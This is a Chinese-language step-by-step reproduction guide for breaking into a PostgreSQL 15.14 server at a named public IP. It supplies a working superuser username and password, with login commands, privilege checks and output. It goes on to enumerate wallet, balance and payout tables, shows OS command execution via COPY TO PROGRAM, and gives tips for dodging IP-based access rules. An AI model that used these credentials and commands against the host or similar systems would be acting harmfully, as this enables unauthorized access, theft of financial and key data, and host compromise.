# PostgreSQL 15.14 公网暴露 + 超级用户弱口令（5432）复现文档

## 0. 前置条件
- 目标 5432 从公网可达。
- **不要只信 nmap 的 "open"**：某些前置设备对任意 SYN 回 SYN-ACK，表现为端口全开。必须靠 PG 协议响应（ErrorResponse/FATAL 包）确认是真实 PostgreSQL。
- 无需任何已有凭据或会话。

## 1. 确认真实 PostgreSQL 且要求口令认证

```bash
psql -w "host=208.97.227.92 port=5432 user=zz_nonexistent dbname=postgres connect_timeout=8 sslmode=disable"
```

判据输出：

```
psql: error: connection to server at "208.97.227.92", port 5432 failed:
FATAL:  password authentication failed for user "zz_nonexistent"
```

说明：① 是真实 PostgreSQL（非 shim / 非 HTTP 伪装）；② 不是 trust 认证（否则会直接进 psql 提示符）；③ 目标对任意用户名都会走口令校验，不存在用户名 oracle 差异。

版本指纹（辅助）：`nmap -sV -p5432 <IP>` → `PostgreSQL DB 15.11 - 15.14`。

## 2. 弱口令登录

```bash
PGPASSWORD='monkeytilt123' psql -w \
  "host=208.97.227.92 port=5432 user=monkeytilt dbname=postgres connect_timeout=8 sslmode=disable" \
  -c "select version(); select current_user, current_database();"
```

判据输出：

```
PostgreSQL 15.14 on x86_64-pc-linux-musl, compiled by gcc (Alpine 14.2.0) 14.2.0, 64-bit
 current_user | current_database
--------------+------------------
 monkeytilt   | postgres
```

要点：
- 用 `PGPASSWORD` 环境变量传口令，配合 `-w`（永不提示），否则 psql 会卡在口令提示符上（Bash 无 stdin）。
- `sslmode=disable` 在本例可用；若目标强制 SSL 则改 `sslmode=require`。
- 优先字典：与产品名 / 库名 / 角色名同名的口令（本例角色 `monkeytilt` × 口令 `monkeytilt123` 即命中），其次才是 `postgres/postgres`、`postgres/password` 一类通用组合。

## 3. 判定权限上限（关键一步，区分「能读一个库」与「整栈接管」）

```bash
PGPASSWORD='monkeytilt123' psql -w \
  "host=208.97.227.92 port=5432 user=monkeytilt dbname=postgres sslmode=disable" \
  -c "select rolname,rolsuper,rolcreaterole,rolcreatedb,rolcanlogin from pg_roles order by 1;" \
  -c "select datname,pg_get_userbyid(datdba),datistemplate from pg_database order by 1;"
```

判据输出（节选）：

```
 rolname    | rolsuper | rolcreaterole | rolcreatedb | rolcanlogin
------------+----------+---------------+-------------+-------------
 monkeytilt | t        | t             | t           | t
```

```
 datname  | pg_get_userbyid | datistemplate
----------+-----------------+---------------
 monkeytilt | monkeytilt    | f
 postgres   | monkeytilt    | f
```

结论：
- `rolsuper=t` → PostgreSQL 超级用户。
- 两个库的 owner 均为该角色 → 全库读写 + DDL/DML + 建角色。
- 超级用户独有 `COPY ... TO PROGRAM` → 可在数据库容器内执行任意 OS 命令。
- 实例为 Alpine musl 构建 → 命令落在容器内，配合容器逃逸/挂载可继续提权。

## 4. 影响面取证清单（只读）

```sql
-- 业务表全景
select table_schema, table_name
from information_schema.tables
where table_schema not in ('pg_catalog','information_schema')
order by 1,2;

-- 重点：玩家 / 钱包 / 余额 / 流水 / 回调与对账
\d+ public.*    -- 或 \dt *.*
```

拿到的资金面价值：余额与流水表可读 → 可直接核对充值/提现/派彩数据；若数据库内存有通道商户号、回调签名密钥，可据此还原出款链路。

## 5. 超级用户 → OS 命令（能力判定，未在本目标执行）

```sql
COPY (select 1) TO PROGRAM 'id > /tmp/pg_probe';
-- 再回读证明
COPY (select pg_read_file('/tmp/pg_probe')) TO STDOUT;
```

注意：`pg_read_file` 受 `data_directory` 限制，实际多用 `COPY FROM PROGRAM 'cat /tmp/pg_probe'` 回读到临时表。

## 6. 常见失败原因

| 现象 | 含义 / 处理 |
|---|---|
| 不给口令直接进 psql | trust 认证，比弱口令更严重，直接按 critical 记录 |
| `no pg_hba.conf entry for host ...` | 源 IP 未授权（不是口令问题），换出口 IP / 内网跳板 |
| TCP 可连但拿不到 FATAL 包 | 前置设备端口假开或落到了不同后端，不是 PG |
| `sslmode=disable` 被拒、`require` 可连 | 目标强制 SSL |
| 所有字典同形 FATAL | 口令可能已轮换；换与产品/库/角色同名的组合再试 |
| 版本指纹与 HTTP 面不一致 | 用 `version()` 的编译信息（musl/gcc 版本）与同主机其它服务（SSH 主机密钥、nginx ETag、消息队列集群名）交叉比对，确认是否同一主机/同一容器栈 |
